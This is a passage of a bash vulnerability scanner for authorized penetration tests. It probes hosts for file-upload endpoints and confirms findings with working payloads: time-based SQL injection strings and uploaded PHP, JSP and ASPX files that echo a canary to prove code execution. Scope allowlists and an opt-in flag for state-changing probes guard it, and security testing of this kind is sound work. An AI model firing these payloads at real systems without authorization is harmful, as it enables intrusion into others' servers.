#!/bin/bash
# =============================================================================
# VAPT Vulnerability Scanner v5 — Verified PoC Generation
#
# Usage: ./scanner.sh <recon_dir> [--quick] [--full] [--skip xss,sqli,...]
#
# UPDATED IN V5:
#   • Bash 3.2 compatible (macOS)
#   • Improved RCE Execution PoC (PHP/JSP/ASPX)
#   • Linear-Scaling SQLi Verifier
#   • Race Condition detection (xargs -P20)
#   • SSTI math-canary probes (Jinja2/Freemarker/Thymeleaf/ERB)
#   • dalfox XSS pipeline integration
# =============================================================================

set -uo pipefail

# macOS compatibility: 'timeout' is Linux-only; use gtimeout or passthrough
export PATH="$PATH:$HOME/go/bin:/opt/homebrew/bin:/usr/local/bin"
if ! command -v timeout &>/dev/null; then
    if command -v gtimeout &>/dev/null; then
        timeout() { gtimeout "$@"; }; export -f timeout
    else
        timeout() { shift; "$@"; }; export -f timeout
    fi
fi

# ── Colours ──────────────────────────────────────────────────────────────────
GREEN='\033[0;32m'
RED='\033[0;31m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
MAGENTA='\033[0;35m'
BOLD='\033[1m'
NC='\033[0m'

log_ok()    { echo -e "${GREEN}[$(ts)] [+]${NC} $1"; }
log_err()   { echo -e "${RED}[$(ts)] [-]${NC} $1"; }
log_warn()  { echo -e "${YELLOW}[$(ts)] [!]${NC} $1"; }
log_info()  { echo -e "${CYAN}[$(ts)] [*]${NC} $1"; }
log_step()  { echo -e "    ${CYAN}[$(ts)] [>]${NC} $1"; }
log_done()  { echo -e "    ${GREEN}[$(ts)] [✓]${NC} $1"; }
log_vuln()  { echo -e "    ${RED}${BOLD}[$(ts)] [VULN]${NC} $1"; }
log_crit()  { echo -e "    ${MAGENTA}${BOLD}[$(ts)] [CRITICAL]${NC} $1"; }
ts()        { date '+%Y-%m-%d %H:%M:%S'; }

# ── Config ────────────────────────────────────────────────────────────────────
RECON_DIR=""
QUICK_MODE=""
FULL_MODE=""
SKIP_CHECKS=""
# State-changing probes are fail-closed. hunt.py sets this to 1 only after the
# operator supplies --allow-destructive; direct scanner.sh users must opt in
# explicitly with VAPT_ALLOW_STATE_CHANGES=1.
ALLOW_STATE_CHANGES="${VAPT_ALLOW_STATE_CHANGES:-0}"

while [ "$#" -gt 0 ]; do
    arg="$1"
    case "$arg" in
        --quick) QUICK_MODE="--quick" ;;
        --full) FULL_MODE="--full" ;;
        --skip) shift; SKIP_CHECKS="${SKIP_CHECKS:-}${SKIP_CHECKS:+,}$1" ;;
        *) RECON_DIR="$arg" ;;
    esac
    shift
done

if [ -z "$RECON_DIR" ] || [ ! -d "$RECON_DIR" ]; then
    echo "Usage: $0 <recon_dir> [--quick] [--full] [--skip xss,sqli,...]" >&2
    exit 1
fi

SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
. "$SCRIPT_DIR/tool_runtime.sh"

# ── P0: scope-lock boundary re-filter (fail-closed) ─────────────────────────────────────────────
# recon.sh persists scope/allow.txt under scope-lock. scanner.sh has no host discovery of its own but
# TRUSTS recon's URL corpus — so a stale/partial recon dir (e.g. a prior non-scope-lock run) could feed
# OFF-SCOPE hosts to active curl/ffuf/nuclei. Re-filter the URL corpora through the EXACT-HOST allowlist
# once, before any active check reads them. Presence of a non-empty allowlist == scope-lock active.
_SCOPE_ALLOW="${SCOPE_ALLOW_FILE:-$RECON_DIR/scope/allow.txt}"
if { [ "${SCOPE_LOCK:-0}" = "1" ] || [ -e "$_SCOPE_ALLOW" ] || [ -n "${SCOPE_ALLOW_FILE:-}" ]; } \
    && [ ! -s "$_SCOPE_ALLOW" ]; then
    log_err "Scope-lock allowlist missing/empty — scanner not started"
    exit 2
fi
if [ -s "$_SCOPE_ALLOW" ]; then
    for _f in "$RECON_DIR/live/urls.txt" "$RECON_DIR/urls/all.txt" "$RECON_DIR/urls/with_params.txt" \
              "$RECON_DIR/urls/api_endpoints.txt" "$RECON_DIR/urls/js_files.txt"; do
        [ -s "$_f" ] || continue
        timeout 30 python3 "$SCRIPT_DIR/scope_checker.py" --scope-lock-filter \
            --allow-file "$_SCOPE_ALLOW" --in "$_f" --out "$_f" 2>/dev/null \
            || : > "$_f"   # filter failure under scope-lock ⇒ fail closed (drop, never scan off-scope)
    done
fi
BASE_DIR="$SCRIPT_DIR"
SESSION_ID=$(basename "$RECON_DIR")
# Support two invocation styles:
#   1. Session path:  recon/<target>/sessions/<id>   → parent's parent basename = <target>
#   2. Parent path:   recon/<target>                  → own basename = <target>
if [[ "$(basename "$(dirname "$RECON_DIR")")" == "sessions" ]]; then
    TARGET=$(basename "$(dirname "$(dirname "$RECON_DIR")")")
else
    TARGET=$(basename "$RECON_DIR")
    SESSION_ID="$(date +%Y%m%d_%H%M%S)"
fi
FINDINGS_DIR="${FINDINGS_OUT_DIR:-$BASE_DIR/findings/$TARGET/sessions/$SESSION_ID}"

# Shared runtime resolution above preserves the invoking Python environment.
export PRIORITY_DIR="$RECON_DIR/priority"
export FINDINGS_DIR

CURL_TIMEOUT=60
# Custom nuclei templates directory (repo-local). Operators can override via env.
# These are scanned alongside official ProjectDiscovery templates so engagement-
# specific overrides (e.g. CVE-2025-68645 Zimbra with custom tags) get hit.
CUSTOM_NUCLEI_TEMPLATES="${CUSTOM_NUCLEI_TEMPLATES:-$SCRIPT_DIR/nuclei-templates}"
# v-next fix (2026-12-08 tool-eval): OPSEC rate caps on EVERY nuclei run in the
# scan. nuclei defaults (rate-limit 150 r/s, concurrency 25) are loud enough to
# trip a fixed-window WAF null-route on sensitive hosts (observed
# 2026-12-08: the engagement target transient TARGET BLOCKED from a nuclei
# burst). Override via VIK_NUCLEI_RATE / VIK_NUCLEI_CONC only for an explicitly
# authorized loud phase. Flag names are nuclei v3.x (-rl/-rate-limit, -c/
# -concurrency); `-rate` is ffuf naming and makes nuclei exit rc=2.
# Deliberately unquoted so it word-splits into flags.
NUCLEI_RATE_FLAGS="-rate-limit ${VIK_NUCLEI_RATE:-10} -c ${VIK_NUCLEI_CONC:-5}"
# idor/jwt/ssrf/graphql are created only if that check actually runs.
# An empty dir is "scanned, zero findings"; do not invent those dirs up front.
mkdir -p "$FINDINGS_DIR"/{upload,xss,sqli,takeover,misconfig,exposure,cves,redirects,auth_bypass,lfi,ssti,cors,smuggling,cloud,manual_review,metasploit,cves_custom,.tmp}

# ── Helpers ───────────────────────────────────────────────────────────────────
file_lines()  { [ -f "${1:-}" ] && wc -l < "$1" | tr -d ' ' || echo 0; }
tool_ok()     { _vik_tool_ok "$1"; }
count_vuln() { local file="$1"; [ -f "$file" ] && [ -s "$file" ] && wc -l < "$file" | tr -d ' ' || echo 0; }

_has_skip() {
    local source="${1:-}"
    local want="${2:-}"
    [[ ",$source," == *",$want,"* ]] || [[ ",$source," == *",all,"* ]]
}

# Checks that the default (non---full) mode does NOT run. They are part of the
# "full" checklist; the orchestrator (vikramaditya.py) passes --full by default
# so the documented "bare run = fullest assessment" contract still holds, but a
# direct ./scanner.sh (or hunt.py without --full) runs the focused set only.
DEFAULT_SKIP_SET="xss,lfi,ssti,ssrf,cors,takeover,misconfig,jwt,graphql,smuggling,redirects,idor,auth_bypass,host_header,exposure,cloud,race"

# Coverage marker — record any skipped/capped/degraded coverage so the reporter
# (and the operator) can see exactly what was NOT covered instead of a silent
# clean pass. Mirrors hunt.py's _mark_degraded convention.
COVERAGE_MARKER_FILE="$FINDINGS_DIR/manual_review/coverage_gaps.txt"
_mark_coverage() {
    # $1 = check/label, $2 = reason
    mkdir -p "$FINDINGS_DIR/manual_review" 2>/dev/null || true
    echo "[COVERAGE-GAP] ${1:-?}: ${2:-unspecified}" >> "$COVERAGE_MARKER_FILE"
}

_csp_headers() {
    if [ -e "$_SCOPE_ALLOW" ] || [ -n "${SCOPE_ALLOW_FILE:-}" ] || [ "${SCOPE_LOCK:-0}" = "1" ]; then
        python3 "$SCRIPT_DIR/scoped_http.py" --allow-file "$_SCOPE_ALLOW" \
            --timeout 8 --headers-only \
            --blocked-log "$FINDINGS_DIR/manual_review/off_scope_redirects.jsonl" "$1"
    else
        curl -sk -L --max-time 8 -o /dev/null -D - "$1"
    fi
}

# P1 — record a genuine tool CRASH (hard signal / unexpected non-zero), distinct from an
# intentional skip/cap. Any crash makes scanner.sh exit non-zero at the end, so hunt.py's
# run_live marks the SCAN phase degraded instead of rendering a clean 0-findings pass.
SCAN_CRASHES=0
_scan_crash() {   # _scan_crash <tool> <rc> [detail]
    SCAN_CRASHES=$((SCAN_CRASHES + 1))
    mkdir -p "$FINDINGS_DIR/manual_review" 2>/dev/null || true
    echo "[SCAN-CRASH] ${1:-?} rc=${2:-?} ${3:-}" >> "$FINDINGS_DIR/manual_review/scanner_crashes.txt"
    _mark_coverage "${1:-?}" "tool crashed (rc=${2:-?}) — results incomplete for this class"
}
# rc 124 (timeout), 134 (SIGABRT), 137 (SIGKILL/OOM), 139 (SIGSEGV) are hard crashes.
_is_crash_rc() { case "${1:-0}" in 124|134|137|139) return 0;; *) return 1;; esac; }

skip_has() {
    local want="$1"
    if _has_skip "${SKIP_CHECKS:-}" "$want"; then
        return 0
    fi
    if [ "$FULL_MODE" != "--full" ] && _has_skip "$DEFAULT_SKIP_SET" "$want"; then
        # Default (focused) mode is dropping a full-checklist class. Record it
        # ONCE so the coverage loss is auditable instead of silent.
        if ! grep -q "\[COVERAGE-GAP\] $want: " "$COVERAGE_MARKER_FILE" 2>/dev/null; then
            log_warn "SKIPPED (default/focused mode): $want — pass --full to run it"
            _mark_coverage "$want" "skipped in default/focused mode (not --full)"
        fi
        return 0
    fi
    return 1
}

# Resolve the live-hosts input using the canonical fallback chain used by the
# "Resolve scan targets" block and Check 3b (CSP). recon writes live/urls.txt
# (one URL per line) and live/httpx_full.txt; it NEVER writes live/httpx_live.txt
# (a path that several checks historically read, iterating zero hosts silently).
# Echoes one host/URL per line on stdout; empty output ⇒ caller should warn.
_resolve_live_hosts() {
    local limit="${1:-0}"   # 0 = no limit
    local src=""
    for f in "$RECON_DIR/live/urls.txt" "$ORDERED_SCAN" "$PRIORITY_DIR/prioritized_hosts.txt"; do
        [ -s "$f" ] && { src="$f"; break; }
    done
    if [ -z "$src" ] && [ -s "$RECON_DIR/live/httpx_full.txt" ]; then
        if [ "$limit" -gt 0 ] 2>/dev/null; then
            awk '{print $1}' "$RECON_DIR/live/httpx_full.txt" | head -"$limit"
        else
            awk '{print $1}' "$RECON_DIR/live/httpx_full.txt"
        fi
        return 0
    fi
    [ -z "$src" ] && return 0
    if [ "$limit" -gt 0 ] 2>/dev/null; then
        awk '{print $1}' "$src" | head -"$limit"
    else
        awk '{print $1}' "$src"
    fi
}

# ── Maturity Module: Advanced Verification Logic ─────────────────────────────

verify_sqli_poc() {
    local url="$1"; local p_idx="$2"; local dialect="$3"
    log_step "  [VERIFY] Linear scaling check on param #$p_idx ($dialect)..."
    
    # 1. Baseline (0s)
    T0_START=$(date +%s%N); curl -sk -o /dev/null --max-time 20 "$url"; T0=$(( ($(date +%s%N) - T0_START) / 1000000 ))
    
    # 2. 1s Sleep — per-dialect payload
    local pl1
    case "$dialect" in
        postgres) pl1="'||pg_sleep(1)--%20" ;;
        mssql)    pl1="';WAITFOR%20DELAY%20'0:0:1'--%20" ;;
        oracle)   pl1="'||DBMS_PIPE.RECEIVE_MESSAGE(CHR(98),1)--%20" ;;
        *)        pl1="'%20AND%20SLEEP(1)--%20" ;;
    esac
    U1=$(echo "$url" | sed "s/=\([^&]*\)/=$pl1/$p_idx")
    T1_START=$(date +%s%N); curl -sk -o /dev/null --max-time 25 "$U1"; T1=$(( ($(date +%s%N) - T1_START) / 1000000 ))

    # 3. 2s Sleep — per-dialect payload
    local pl2
    case "$dialect" in
        postgres) pl2="'||pg_sleep(2)--%20" ;;
        mssql)    pl2="';WAITFOR%20DELAY%20'0:0:2'--%20" ;;
        oracle)   pl2="'||DBMS_PIPE.RECEIVE_MESSAGE(CHR(98),2)--%20" ;;
        *)        pl2="'%20AND%20SLEEP(2)--%20" ;;
    esac
    U2=$(echo "$url" | sed "s/=\([^&]*\)/=$pl2/$p_idx")
    T2_START=$(date +%s%N); curl -sk -o /dev/null --max-time 30 "$U2"; T2=$(( ($(date +%s%N) - T2_START) / 1000000 ))
    
    D1=$(( T1 - T0 )); D2=$(( T2 - T1 ))
    # Allow 200ms jitter
    if [ "$D1" -gt 800 ] && [ "$D2" -gt 800 ]; then
        log_crit "  [POC-CONFIRMED] Linear scaling: T0=${T0}ms T1=${T1}ms T2=${T2}ms"
        return 0
    fi
    return 1
}

verify_upload_poc() {
    local upload_url="$1"; local base_url=$(echo "$upload_url" | cut -d'/' -f1-3); local ts=$(date +%s)

    if [ "$ALLOW_STATE_CHANGES" != "1" ]; then
        _mark_coverage "upload-verification" "executable upload and execution probe skipped; explicit state-change authorization was not supplied"
        return 2
    fi
    
    # Tech Detection
    local ext="php"; local payload='<?php echo "RCE-VAL-".(7*7); ?>'
    local headers=$(curl -sk -I --max-time 5 "$upload_url" || true)
    if echo "$headers" | grep -qi "jsp\|java\|tomcat"; then ext="jsp"; payload='<% out.print("RCE-VAL-" + (7*7)); %>'; fi
    if echo "$headers" | grep -qi "asp\|aspx\|\.net"; then ext="aspx"; payload='<% Response.Write("RCE-VAL-" + (7*7)) %>'; fi
    
    local canary="proof_${ts}.${ext}"
    echo "$payload" > "/tmp/$canary"
    log_step "  [VERIFY] Attempting RCE-Execution PoC (${ext}): $upload_url..."
    
    local upload_accepted=0
    for param in "file" "upload" "FileData" "userfile" "image"; do
        # Try upload — capture the response body so we can recover the stored
        # path the app returns (many apps reply with the saved URL/filename),
        # instead of only guessing 7 hardcoded directories.
        local up_resp
        up_resp=$(curl -sk -F "${param}=@/tmp/${canary}" --max-time 10 "$upload_url" 2>/dev/null || true)

        # Build a probe list: the canary path(s) the upload response disclosed
        # come FIRST, then the static fallback directories.
        local probe_paths=""
        # Pull any URL or path token in the response that references our canary
        # filename (covers JSON {"url":"..."} , {"path":"..."} , HTML href, etc.)
        local disclosed
        disclosed=$(echo "$up_resp" | grep -oE "(https?://[^\"'<> ]+/)?[^\"'<> ]*${canary}" | sort -u | head -5 || true)
        if [ -n "$disclosed" ]; then
            upload_accepted=1
            while IFS= read -r d; do
                [ -z "$d" ] && continue
                case "$d" in
                    http://*|https://*) probe_paths="$probe_paths $d" ;;
                    /*)                 probe_paths="$probe_paths ${base_url}${d}" ;;
                    *)                  probe_paths="$probe_paths ${base_url}/${d}" ;;
                esac
            done <<< "$disclosed"
        fi
        # Static fallback dirs (still appended so we don't regress prior coverage)
        for dir in "/" "/uploads/" "/files/" "/media/" "/temp/" "/images/" "/wp-content/uploads/"; do
            probe_paths="$probe_paths ${base_url}${dir}${canary}"
        done

        # Check disclosed path(s) first, then the fallback dirs
        for probe_url in $probe_paths; do
            local resp=$(curl -sk -f --max-time 5 "$probe_url" || true)
            if echo "$resp" | grep -q "RCE-VAL-49"; then
                log_crit "  [POC-RCE-CONFIRMED] Code Execution Verified: $probe_url"
                echo "[RCE-POC] $probe_url" >> "$FINDINGS_DIR/upload/verified_rce_pocs.txt"
                rm -f "/tmp/$canary"; return 0
            elif echo "$resp" | grep -q "RCE-VAL-"; then
                upload_accepted=1
                log_vuln "  [POC-UPLOAD-ONLY] File saved but NOT executed (Source visible): $probe_url"
                echo "[UPLOAD-ONLY-POC] $probe_url" >> "$FINDINGS_DIR/upload/verified_upload_pocs.txt"
            fi
        done
    done
    # The upload POST was accepted (server disclosed our canary path or echoed
    # the payload) but we never located the stored file at a probed location —
    # don't lose that signal: real sinks that store outside the probed dirs are
    # otherwise silent false negatives.
    if [ "$upload_accepted" -eq 1 ]; then
        log_vuln "  [UPLOAD-ACCEPTED-UNVERIFIED] Upload accepted but canary not retrieved at probed paths: $upload_url"
        echo "[UPLOAD-ACCEPTED-UNVERIFIED] $upload_url | canary=$canary stored but not located — manual review" >> "$FINDINGS_DIR/upload/accepted_unverified.txt"
    fi
    rm -f "/tmp/$canary"; return 1
}

# ── Resolve scan targets ──────────────────────────────────────────────────────
ORDERED_SCAN="$FINDINGS_DIR/ordered_scan_targets.txt"
: > "$ORDERED_SCAN"
for f in "$PRIORITY_DIR/critical_hosts.txt" "$PRIORITY_DIR/high_hosts.txt" "$PRIORITY_DIR/prioritized_hosts.txt" "$RECON_DIR/live/urls.txt"; do
    [ -s "$f" ] && cat "$f" >> "$ORDERED_SCAN"
done
# Clean and uniqify
awk '!seen[$0]++' "$ORDERED_SCAN" > "${ORDERED_SCAN}.tmp" && mv "${ORDERED_SCAN}.tmp" "$ORDERED_SCAN"
# Priority files can outlive the scoped recon corpus. Re-apply the canonical
# exact-host allowlist to the final active target list immediately before use.
if [ -s "$_SCOPE_ALLOW" ]; then
    timeout 30 python3 "$SCRIPT_DIR/scope_checker.py" --scope-lock-filter \
        --allow-file "$_SCOPE_ALLOW" --in "$ORDERED_SCAN" --out "$ORDERED_SCAN" 2>/dev/null \
        || : > "$ORDERED_SCAN"
fi
[ ! -s "$ORDERED_SCAN" ] && log_err "No scan targets found" && exit 1

# ── Check 0: Upload Surface Discovery ──────────────────────────────────
if ! skip_has upload; then
    log_info "Check 0: Upload Surface Discovery"
    CATCHALL_HOSTS=""
    # Per-host body-hash fingerprint of the soft-404 response (kept in a tmp
    # file because bash 3.2 on macOS lacks associative arrays). Each line:
    #   <host>\t<md5>
    # SPA catchalls return the same HTML shell for every path with HTTP 200
    # and no "404" marker, so a status-only check is not enough.
    SOFT404_FILE=$(mktemp -t scanner_soft404.XXXXXX 2>/dev/null \
        || mktemp /tmp/scanner_soft404_XXXXXX 2>/dev/null \
        || echo "/tmp/scanner_soft404_$$_$RANDOM.txt")
    : > "$SOFT404_FILE"
    # Cap shared by the baseline/catchall loop AND the upload probe loop below —
    # they MUST cover the same host set, else hosts 11-30 get probed with no
    # soft-404 baseline and fire spurious [UPLOAD-CANDIDATE]s.
    UPLOAD_MAX_HOSTS=30
    log_step "Detecting catchall behavior..."
    # Process substitution (not pipe) so loop body runs in the parent shell —
    # otherwise CATCHALL_HOSTS mutations evaporate.
    while read -r host; do
        [ -z "$host" ] && continue
        # Probe FOUR random URL shapes with two probes each. Catchalls come in
        # different flavors:
        #   • SPA / WordPress: every path returns 200 with the same shell
        #   • API gateway: every /api/<random> returns 401 with same body
        #   • Admin panel: every /admin/<random> returns 403/login redirect
        #   • Hard 404 page: 404 with same body (still useful as opportunistic filter)
        # Two probes per shape; if both agree on (code, hash), record as a
        # baseline-skip pattern for this host. Multiple shapes → multiple
        # entries in $SOFT404_FILE for the same host (probe loop matches any).
        SAW_CONFIRMED_CATCHALL=0
        for shape in "" "/api" "/admin" "/static"; do
            SIG_A=""; SIG_B=""; LAST_BODY=""
            for n in 1 2; do
                PROBE_URL="${host%/}${shape}/non_existent_$(date +%s%N)_${n}_$$_$RANDOM"
                RESP=$(curl -sk --max-time 8 -o - -w "\nHTTP_CODE:%{http_code}" "$PROBE_URL" 2>/dev/null)
                CODE_N=$(echo "$RESP" | tail -1 | sed 's/HTTP_CODE://')
                BODY_N=$(echo "$RESP" | sed '$d')
                HASH_N=$(echo -n "$BODY_N" | md5 2>/dev/null || echo -n "$BODY_N" | md5sum | awk '{print $1}')
                if [ "$n" = "1" ]; then
                    SIG_A="${CODE_N}|${HASH_N}"
                else
                    SIG_B="${CODE_N}|${HASH_N}"
                    LAST_BODY="$BODY_N"
                fi
            done
            if [ -n "$SIG_A" ] && [ "$SIG_A" = "$SIG_B" ]; then
                BASE_CODE=$(echo "$SIG_A" | cut -d'|' -f1)
                BASE_HASH=$(echo "$SIG_A" | cut -d'|' -f2)
                BODY_LEN=$(echo -n "$LAST_BODY" | wc -c | tr -d ' ')
                printf '%s\t%s\t%s\n' "$host" "$BASE_CODE" "$BASE_HASH" >> "$SOFT404_FILE"
                # 200 catchall is so noisy on probes that we hard-skip the host.
                if [ "$BASE_CODE" = "200" ]; then
                    log_warn "Catchall-200 detected: $host (shape='${shape:-/}', ${BODY_LEN} B fingerprint)"
                    CATCHALL_HOSTS="${CATCHALL_HOSTS},${host}"
                    SAW_CONFIRMED_CATCHALL=1
                # 401/403/404 catchalls just suppress noise via hash match.
                elif [ "$BASE_CODE" = "401" ] || [ "$BASE_CODE" = "403" ] || [ "$BASE_CODE" = "404" ]; then
                    log_warn "Catchall-${BASE_CODE} on shape '${shape:-/}': $host (${BODY_LEN} B baseline)"
                fi
            fi
        done
    done < <(head -"$UPLOAD_MAX_HOSTS" "$ORDERED_SCAN")

    # ── Path list ────────────────────────────────────────────────────────
    # Static seed list (~85 entries) covers generic, framework-specific,
    # WordPress, file-manager, profile-photo and import surfaces. Then we
    # augment with recon-derived candidates extracted from the crawled URL
    # corpus (urls/with_params.txt, api_endpoints.txt, all.txt, js_files.txt).
    PROBE_PATHS=(
        # Generic upload endpoints
        "/upload" "/upload/" "/upload.php" "/upload.aspx" "/upload.jsp" "/upload.do" "/upload.action"
        "/uploads" "/uploads/" "/uploader" "/uploader.php" "/upload/index.php" "/upload/file"
        "/uploadfile" "/UploadFile.aspx" "/Upload.ashx" "/UploadHandler.ashx" "/FileUpload.aspx"
        "/file-upload" "/fileupload" "/files/upload" "/files" "/files/" "/file"
        # API upload endpoints
        "/api/upload" "/api/v1/upload" "/api/v2/upload" "/api/v3/upload"
        "/api/files" "/api/files/upload" "/api/v1/files" "/api/v2/files"
        "/api/v1/attachments" "/api/v2/attachments" "/api/attachment"
        "/api/v1/media" "/api/v2/media" "/api/media" "/api/media/upload"
        "/api/avatar" "/api/v1/avatar" "/api/profile/photo" "/api/profile/avatar"
        "/api/upload/sign" "/api/s3/sign" "/api/presign" "/api/v1/presign"
        "/api/import" "/api/v1/import" "/api/v2/import" "/api/import/file"
        # WordPress (HIGH priority on this engagement — 14 WP hosts in scope)
        "/wp-admin/async-upload.php" "/wp-admin/media-new.php" "/wp-admin/upload.php"
        "/wp-json/wp/v2/media" "/wp-content/uploads/"
        # File managers / WYSIWYG connectors
        "/filemanager/index.php" "/filemanager/upload.php" "/filemanager/connectors/php/connector.php"
        "/ckfinder/core/connector/php/connector.php" "/ckfinder/connector"
        "/fckeditor/editor/filemanager/connectors/php/connector.php"
        "/elfinder.php" "/elfinder/php/connector.minimal.php"
        "/kcfinder/browse.php" "/kcfinder/upload.php"
        "/responsivefilemanager/filemanager/upload.php"
        "/tinymce/plugins/upload" "/tinymce/upload"
        # Profile / avatar (often missed; high-value)
        "/profile/photo" "/profile/upload" "/profile/avatar" "/avatar/upload"
        "/user/avatar" "/account/photo" "/me/avatar" "/me/photo"
        # Image / media services
        "/media/upload" "/photo/upload" "/gallery/upload" "/image/upload" "/images/upload"
        # Admin panels (Joomla / Drupal / generic)
        "/admin/upload" "/admin/files" "/admin/media" "/admin/file-manager" "/admin/import"
        "/administrator/index.php?option=com_media"
        "/sites/default/files/"
        # Framework-specific
        "/storage/uploads" "/storage/app/public/uploads"
        "/active_storage/blobs" "/rails/active_storage/disk"
        "/UploadServlet" "/fileupload.jsp"
        # GraphQL (multipart-spec uploads)
        "/graphql" "/api/graphql"
    )

    # ── Recon-derived candidates ─────────────────────────────────────────
    # Pull URL paths from the crawled corpus that look upload-related, dedupe,
    # strip query strings and static-asset extensions, cap at 80.
    if [ -d "$RECON_DIR/urls" ]; then
        RECON_PATHS_FILE=$(mktemp -t scanner_recon_paths.XXXXXX 2>/dev/null \
            || mktemp /tmp/scanner_recon_paths_XXXXXX 2>/dev/null \
            || echo "/tmp/scanner_recon_paths_$$_$RANDOM.txt")
        cat "$RECON_DIR/urls/with_params.txt" \
            "$RECON_DIR/urls/api_endpoints.txt" \
            "$RECON_DIR/urls/all.txt" \
            "$RECON_DIR/urls/js_files.txt" 2>/dev/null \
            | grep -iE "upload|file[_-]?upload|attach|avatar|photo|/media/|/import/|/files?/" \
            | grep -ivE "\.(css|js|png|jpe?g|gif|svg|woff2?|ttf|eot|ico|map|webp|mp4|mp3|pdf)(\?|$)" \
            | sed -E 's|^https?://[^/]+||; s|\?.*$||; s|#.*$||' \
            | awk 'length>0 && length<200 && !seen[$0]++' \
            | head -80 > "$RECON_PATHS_FILE"
        RECON_COUNT=$(wc -l < "$RECON_PATHS_FILE" | tr -d ' ')
        if [ "$RECON_COUNT" -gt 0 ]; then
            log_step "Recon corpus contributed $RECON_COUNT additional candidate paths"
            while IFS= read -r p; do
                [ -z "$p" ] && continue
                PROBE_PATHS+=("$p")
            done < "$RECON_PATHS_FILE"
        fi
        rm -f "$RECON_PATHS_FILE"
    fi
    log_step "Probing ${#PROBE_PATHS[@]} upload-candidate paths × hosts..."

    # ── Probe loop ───────────────────────────────────────────────────────
    # P1 time-box: on a large estate this hosts×paths probe (with a POST retry per
    # 401/403) consumed the ENTIRE scanner batch timeout (2×3600s SIGKILL on a
    # 75-host WAF-403 target) — SQLi/XSS/SSTI never ran. Bound Check 0 to a budget
    # so the high-value checks always get time. Set CHECK0_BUDGET=0 to disable.
    CHECK0_BUDGET="${CHECK0_BUDGET:-600}"
    _C0_DEADLINE=$(( $(date +%s) + CHECK0_BUDGET ))
    _C0_TIMEOUT=0
    AUTH_FILE="$FINDINGS_DIR/upload/auth_required.txt"
    while read -r host; do
        [ -z "$host" ] && continue
        [ "$_C0_TIMEOUT" = 1 ] && break
        # Hard skip: confirmed catchall (both random probes agreed on
        # status+hash) — the baseline body would mask any real upload sink.
        # Whole-token match (same ,token, convention as _has_skip) — an
        # unanchored substring test wrongly skips hosts that merely contain a
        # catchall host as a prefix/substring.
        case ",$CATCHALL_HOSTS," in *",$host,"*) continue ;; esac
        # Look up ALL per-host baseline (code, hash) pairs — there can be one
        # per URL shape (e.g. apex returns 404, /api/* returns 401, /admin/*
        # returns 403 with three distinct signatures, all worth filtering).
        # Format: "<code1>|<hash1>" newline-separated.
        EXPECTED_TUPLES=$(awk -v h="$host" -F '\t' '$1==h{print $2"|"$3}' "$SOFT404_FILE" 2>/dev/null)
        for path in "${PROBE_PATHS[@]}"; do
            if [ "$CHECK0_BUDGET" != 0 ] && [ "$(date +%s)" -ge "$_C0_DEADLINE" ]; then
                log_warn "Check 0 (upload discovery) hit its ${CHECK0_BUDGET}s budget — stopping so SQLi/XSS/SSTI get scan time (raise CHECK0_BUDGET to probe more)"
                _mark_coverage "upload" "upload-surface discovery time-boxed at ${CHECK0_BUDGET}s — not all hosts/paths probed"
                _C0_TIMEOUT=1
                break
            fi
            U="${host%/}${path}"
            RESP=$(curl -sk --max-time 5 -o - -w "\nHTTP_CODE:%{http_code}" "$U" 2>/dev/null)
            CODE=$(echo "$RESP" | tail -1 | sed 's/HTTP_CODE://')
            BODY=$(echo "$RESP" | sed '$d')

            # Universal filter: if (CODE, body_hash) matches ANY recorded
            # baseline for this host, it's catchall noise (works for SPA-200,
            # API-401, admin-403, hard-404 patterns).
            if [ -n "$EXPECTED_TUPLES" ]; then
                BODY_HASH=$(echo -n "$BODY" | md5 2>/dev/null || echo -n "$BODY" | md5sum | awk '{print $1}')
                THIS_TUPLE="${CODE}|${BODY_HASH}"
                if echo "$EXPECTED_TUPLES" | grep -qxF "$THIS_TUPLE"; then
                    continue
                fi
            fi

            # Path A — GET 200 path: classic file-manager / web-shell-able sink.
            if [ "$CODE" = "200" ]; then
                # Skip explicit soft-404 markers in the body.
                if echo "$BODY" | grep -qiE "404|not[ -]?found|page.*does.*not.*exist|page n[ao]t found|nothing found"; then
                    continue
                fi
                # Skip suspiciously short bodies (empty stubs / forbidden templates).
                BODY_LEN=$(echo -n "$BODY" | wc -c | tr -d ' ')
                [ "$BODY_LEN" -lt 200 ] && continue
                log_vuln "Found upload path (GET 200): $U"
                echo "[UPLOAD-CANDIDATE] $U" >> "$FINDINGS_DIR/upload/active_upload_probe.txt"
                verify_upload_poc "$U"
                continue
            fi

            # Path B — POST-probe for endpoints that exist but reject GET.
            # 405 → method not allowed (endpoint definitely exists, accepts non-GET).
            # 401/403 → endpoint exists but auth-gated.
            # 415 → unsupported media type (endpoint exists, expects different content).
            if [ "$CODE" = "405" ] || [ "$CODE" = "401" ] || [ "$CODE" = "403" ] || [ "$CODE" = "415" ]; then
                if [ "$ALLOW_STATE_CHANGES" != "1" ]; then
                    echo "[UPLOAD-ENDPOINT-CANDIDATE] $U (GET=$CODE; POST not sent without explicit state-change authorization)" >> "$FINDINGS_DIR/manual_review/upload_candidates.txt"
                    continue
                fi
                POST_CODE=$(curl -sk --max-time 5 -o /dev/null -w "%{http_code}" \
                    -X POST -F "file=@/dev/null;filename=test.txt;type=text/plain" "$U" 2>/dev/null)
                # 200/201/202 = upload accepted (high-value).
                if [ "$POST_CODE" = "200" ] || [ "$POST_CODE" = "201" ] || [ "$POST_CODE" = "202" ]; then
                    log_vuln "POST upload accepted: $U (GET=$CODE → POST=$POST_CODE)"
                    echo "[UPLOAD-CANDIDATE-POST] $U (GET=$CODE → POST=$POST_CODE)" >> "$FINDINGS_DIR/upload/active_upload_probe.txt"
                    verify_upload_poc "$U"
                # 400/422 = validation rejection — endpoint exists, accepts uploads but our payload was malformed.
                elif [ "$POST_CODE" = "400" ] || [ "$POST_CODE" = "422" ]; then
                    log_warn "POST upload endpoint (validation reject): $U (POST=$POST_CODE)"
                    echo "[UPLOAD-CANDIDATE-VALIDATION] $U (POST=$POST_CODE)" >> "$FINDINGS_DIR/upload/active_upload_probe.txt"
                # 401/403 = auth wall — record for later authenticated re-test.
                elif [ "$POST_CODE" = "401" ] || [ "$POST_CODE" = "403" ]; then
                    echo "[UPLOAD-CANDIDATE-AUTH] $U (GET=$CODE POST=$POST_CODE)" >> "$AUTH_FILE"
                fi
            fi
        done
    done < <(head -"$UPLOAD_MAX_HOSTS" "$ORDERED_SCAN")
    rm -f "$SOFT404_FILE"
    # The 600s Check 0 box always writes status.json. An empty upload dir
